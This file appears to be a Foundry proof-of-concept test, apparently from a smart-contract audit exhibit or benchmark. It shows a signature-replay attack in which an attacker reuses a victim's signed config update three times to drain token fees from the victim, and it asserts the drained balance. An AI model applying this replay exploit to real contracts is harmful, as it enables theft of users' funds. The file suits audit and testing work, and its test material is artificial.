// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_456_L08_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    address victim;
    address attacker = address(0xA77AC);
    bytes32 projectId;
    bytes32 requestID;
    string constant PROPOSAL = "base64Proposal";
    string constant UPDATED = "updatedConfig";
    string constant SERVER = "app.crestal.network";

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        projectId = keccak256("replay-project");
        bytes32 d = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, d);
        requestID = blueprint.createAgentWithTokenWithSig(
            projectId, PROPOSAL, workerAddress, SERVER, address(mockToken), abi.encodePacked(r, s, v)
        );
    }

    function _updateSig() private view returns (bytes memory) {
        bytes32 d = blueprint.getRequestDeploymentDigest(projectId, UPDATED, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, d);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes memory sig = _updateSig();

        // Legitimate first use of the signature by the victim.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, UPDATED, sig);

        // Attacker replays the same signature; fees are charged to the victim each time.
        for (uint256 i = 0; i < 3; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, UPDATED, sig);
        }

        assertEq(mockToken.balanceOf(victim), 600e18, "replay did not drain victim");
    }
}
